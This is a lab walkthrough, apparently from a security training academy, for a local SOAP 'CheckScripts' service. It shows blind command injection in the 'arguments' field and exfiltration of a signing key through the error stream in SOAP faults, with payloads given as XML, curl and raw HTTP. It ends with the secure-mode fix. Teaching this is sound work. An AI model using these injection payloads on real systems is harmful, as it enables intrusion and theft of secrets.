# Walkthrough — Legacy agent service: faults that leak the error stream

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/CheckScripts?wsdl` ·
**Worker:** `scripts-agent-01` (Debian, `/bin/sh` = dash)

## 1. Get a key and read the WSDL

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/CheckScripts?wsdl"
   ```

2. The namespace is `urn:nexaops:agent:checkscripts:v1`. `ListChecks` lists the installed checks;
   `ValidateCheck(checkName, arguments)` runs one once and answers `valid=true` — or the `CheckFailure` fault,
   whose detail carries "the check's error messages".

## 2. Use the service normally

3. Save this envelope as `list.xml` and call `ListChecks`:

   ```xml
   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaops:agent:checkscripts:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><c:ListChecks/></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/CheckScripts" --data-binary @list.xml -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:checkscripts:v1/ListChecks"'
   ```

   Three checks: `log-errors <log file> <max errors>`, `backup-age <backup set> <max hours>` and
   `disk-usage <mount point> <max percent>`.

4. Replace the body with a validation (`SOAPAction: "urn:nexaops:agent:checkscripts:v1/ValidateCheck"`):

   ```xml
   <c:ValidateCheck><c:checkName>log-errors</c:checkName><c:arguments>application.log 5</c:arguments></c:ValidateCheck>
   ```

   The answer is only `<valid>true</valid>`. With `application.log 1` it is a fault instead:

   ```xml
   <faultcode>soap:Server</faultcode><faultstring>Check log-errors failed validation (exit status 2).</faultstring>
   <detail><message>log-errors: application.log has 3 error lines (limit 1)</message></detail>
   ```

## 3. Test for a shell — blind

5. `application.log 5; sleep 3` takes three seconds longer: the arguments reach a shell. But
   `application.log 5; id` still answers only `valid=true`. The check's standard output — and that of anything
   you append — is discarded. Only two things come back: the exit status (valid or not) and, when the check fails,
   the last lines of its **error stream**.

## 4. Turn the fault into an output channel

6. Write to standard error and fail on purpose. Inside XML, `&` must be written `&amp;`:

   ```xml
   <c:arguments>application.log 5; ls conf >&amp;2; exit 3</c:arguments>
   ```

   The fault's detail lists `scripts-signing.key` and `scripts.conf`.

## 5. Execute the objective

7. ```xml
   <c:ValidateCheck><c:checkName>log-errors</c:checkName>
     <c:arguments>application.log 5; cat conf/scripts-signing.key >&amp;2; exit 3</c:arguments></c:ValidateCheck>
   ```

   ```bash
   curl -s "$NX/soap/CheckScripts" --data-binary @validate.xml -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:checkscripts:v1/ValidateCheck"'
   ```

   The fault says `exit status 3`, and `<detail><message>` is the key, `csk-…`.

The same request as raw HTTP:

```http
POST /soap/CheckScripts HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:checkscripts:v1/ValidateCheck"

<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaops:agent:checkscripts:v1" xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><s:Header><wsse:Security><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></s:Header><s:Body><c:ValidateCheck><c:checkName>log-errors</c:checkName><c:arguments>application.log 5; cat conf/scripts-signing.key >&amp;2; exit 3</c:arguments></c:ValidateCheck></s:Body></s:Envelope>
```

## How completion is detected

The agent generates a new signing key on every reset. The Academy marks the lab solved when a `checks.validate`
result from `scripts-agent-01` — the error lines NexaOps puts in the fault — contains that key while the agent
uses its vulnerable implementation.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `application.log 5` still answers `valid=true`, and `application.log 1` still fails — with
   `failed validation (exit status 2).` and no detail.
3. The objective's arguments are a `soap:Client` fault:
   `arguments must be up to 8 values of letters, digits and . _ / : = - separated by spaces.`

## Why the fix works

```python
tokens = arguments.split()
if len(tokens) > 8 or any(not ARG_RE.fullmatch(t) for t in tokens):   # [A-Za-z0-9_./:=-]{1,128}
    raise UserError("arguments must be up to 8 values …")
res = ctx.run(["sh", f"checks/{name}.sh", *tokens])                    # no shell parses the values
return {"checkName": name, "valid": False, "exitCode": res.returncode, "errors": []}   # stderr stays in the log
```

Each value reaches the script as one positional parameter, so there is nothing to separate or redirect. And the
client gets a fixed message: even a script's own error text never leaves the agent.
